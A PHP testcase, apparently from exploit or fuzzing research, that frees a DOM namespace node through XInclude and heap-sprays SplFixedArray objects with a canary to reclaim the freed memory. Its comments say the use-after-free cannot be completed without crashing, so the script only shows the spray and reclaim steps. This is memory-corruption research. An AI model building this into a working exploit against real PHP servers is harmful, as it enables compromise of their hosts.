<?php
// 22624 reclaim — NOT PROVABLE
//
// access_offset=0 targets xmlNode._private, a pointer that
// php_dom_object_get_data unconditionally dereferences. Any random
// canary at offset 0 forms an invalid pointer → SIGSEGV → oracle fail.
// See notes/22624_reclaim.txt for full analysis.
//
// This testcase demonstrates the spray/reclaim mechanics (exits 0)
// but cannot trigger the use_site with the freed pointer without crashing.

error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
if ($canary_hex === false) exit(1);
$canary = hex2bin($canary_hex);
$canary_val = unpack('q', str_pad($canary, 8, "\x00"))[1];

$doc = new DOMDocument();
$incl = __DIR__ . '/22624/included.xml';
$doc->loadXML('<?xml version="1.0"?>
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file://' . $incl . '" xmlns:local="urn:test"/>
</root>');

$xpath = new DOMXPath($doc);
$xpath->registerNamespace('xi', 'http://www.w3.org/2001/XInclude');
$xi = $xpath->query('//xi:include')->item(0);
$ns = $xpath->query('namespace::local', $xi)->item(0);

$doc->xinclude();

// Spray bin-128: SplFixedArray elements = 8 * 16 = 128 bytes.
// Element 0 value at offset 0 = canary as int64.
$spray = [];
for ($i = 0; $i < 4000; $i++) {
    $a = new SplFixedArray(8);
    $a[0] = $canary_val;
    $spray[] = $a;
}

// Cannot access $ns->parentNode — it dereferences canary as pointer → SIGSEGV.
// Without this access, the use_site is never reached with the freed pointer.

exit(0);
